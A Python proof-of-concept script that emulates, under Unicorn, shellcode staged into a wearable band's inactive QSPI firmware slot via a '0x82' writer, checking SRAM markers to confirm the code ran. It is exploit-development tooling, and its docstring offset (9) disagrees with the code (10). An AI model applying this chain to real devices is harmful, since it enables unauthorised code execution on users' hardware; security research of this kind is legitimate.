#!/usr/bin/env python3
"""Execute the staged shellcode from the QSPI slot address under Unicorn.

`make_blob.py` puts shellcode at file offset 9; the `0x82` writer stores file
offset `i` at `slot_base + i`, and the inactive slot is memory-mapped.  This
script maps the QSPI window, places the blob at the slot base, calls
`slot_base + 9` and checks the SRAM markers the shellcode writes.

Nothing talks to the band.

Usage:
    python3 poc_slot.py [stage82.bin] [slot_base]
"""

from __future__ import annotations

import struct
import sys

from unicorn import UC_ARCH_ARM, UC_HOOK_CODE, UC_MODE_THUMB, Uc
from unicorn.arm_const import UC_ARM_REG_PC, UC_ARM_REG_SP

FLASH_BASE = 0x0000_0000
FLASH_SIZE = 0x0024_0000
SRAM_BASE = 0x2000_0000
SRAM_SIZE = 0x0008_0000
SRAM_TOP = SRAM_BASE + SRAM_SIZE - 0x100
TRAP = 0x0FF0_0000
MARKER_A = 0x2000_0100
MARKER_B = 0x2000_0104


def main(argv: list[str]) -> int:
    blob_path = argv[1] if len(argv) > 1 else "/tmp/opencode/stage82.bin"
    slot = int(argv[2], 0) if len(argv) > 2 else 0x1640_0000
    blob = open(blob_path, "rb").read()
    entry = slot + 10  # even file offset; Thumb target is entry | 1

    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    uc.mem_map(FLASH_BASE, FLASH_SIZE)
    uc.mem_map(SRAM_BASE, SRAM_SIZE)
    uc.mem_map(TRAP, 0x1000)
    uc.mem_write(TRAP, b"\xfe\xe7")
    # Map the QSPI window around the slot (enough for the blob).
    window = 0x0010_0000
    uc.mem_map(slot, window)
    uc.mem_write(slot, blob)

    seen: list[int] = []

    def hook(uc, address, _size, _user):
        seen.append(address)

    uc.hook_add(UC_HOOK_CODE, hook)
    uc.reg_write(UC_ARM_REG_SP, SRAM_TOP)
    try:
        uc.emu_start(entry | 1, 0, count=200)
    except Exception as exc:  # noqa: BLE001
        print(f"emulation error: {exc}")

    a = struct.unpack("<I", bytes(uc.mem_read(MARKER_A, 4)))[0]
    b = struct.unpack("<I", bytes(uc.mem_read(MARKER_B, 4)))[0]
    print(f"blob: {blob_path} ({len(blob)} bytes)")
    print(f"slot: 0x{slot:08x}, entry: 0x{entry | 1:08x}")
    print(f"executed {len(seen)} instructions, first: 0x{seen[0]:08x}" if seen else "no code executed")
    print(f"marker 0x{MARKER_A:08x} = 0x{a:08x}")
    print(f"marker 0x{MARKER_B:08x} = 0x{b:08x}")
    ok = a == 0xDEADBEEF and b == 0x42
    print("shellcode from slot:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
